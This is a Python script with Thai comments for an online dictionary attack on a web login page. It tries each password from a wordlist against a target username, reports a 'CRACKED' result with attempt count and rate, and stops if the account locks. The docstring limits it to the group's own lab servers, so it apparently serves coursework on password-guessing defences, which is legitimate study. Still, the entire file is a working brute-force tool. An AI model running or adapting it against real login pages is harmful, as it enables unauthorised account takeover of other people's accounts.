#!/usr/bin/env python3
"""
A-01: Online Dictionary Attack - ลองรหัสผ่านจาก Wordlist ทีละคำกับผู้ใช้เป้าหมาย
ตัวอย่าง:
  python dictionary_attack.py --url http://192.168.1.10/Login1 --user user1 --wordlist small_wordlist.txt
  python dictionary_attack.py --url http://192.168.1.10/Login2 --user user2 --wordlist small_wordlist.txt
  python dictionary_attack.py --url http://192.168.1.10/Login3 --user user3 --wordlist small_wordlist.txt
ใช้เฉพาะระบบ Lab ของกลุ่มตัวเองเท่านั้น
"""
import argparse
import time
from lab_common import new_session, try_login


def main() -> None:
    ap = argparse.ArgumentParser(description="Online Dictionary Attack สำหรับ Lab Grp2")
    ap.add_argument("--url", required=True, help="URL หน้า Login เช่น http://<SERVER_IP>/Login1")
    ap.add_argument("--user", required=True, help="Username เป้าหมาย")
    ap.add_argument("--wordlist", default="small_wordlist.txt")
    ap.add_argument("--delay", type=float, default=0.0, help="หน่วงระหว่าง Request (วินาที)")
    args = ap.parse_args()

    with open(args.wordlist, encoding="utf-8", errors="ignore") as fh:
        passwords = [line.strip() for line in fh if line.strip()]

    print(f"[*] Target: {args.url} | User: {args.user} | Wordlist: {len(passwords)} entries")
    session = new_session()
    start = time.time()
    locked_at = None

    for i, password in enumerate(passwords, 1):
        result = try_login(session, args.url, args.user, password)
        elapsed = time.time() - start
        print(f"[{i}/{len(passwords)}] {args.user}:{password} -> {result} ({elapsed:.1f}s)")
        if result == "SUCCESS":
            print(f"[+] CRACKED! username={args.user} password={password} attempts={i} time={elapsed:.2f}s rate={i / max(elapsed, 0.01):.1f} req/s")
            return
        if result == "LOCKED" and locked_at is None:
            locked_at = i
            print(f"[!] Account locked at attempt {i} (ระบบป้องกันทำงาน) - หยุดการโจมตี")
            return
        if args.delay:
            time.sleep(args.delay)

    elapsed = time.time() - start
    print(f"[-] FAILED: ไม่พบรหัสผ่านใน Wordlist | attempts={len(passwords)} time={elapsed:.2f}s rate={len(passwords) / max(elapsed, 0.01):.1f} req/s")


if __name__ == "__main__":
    main()
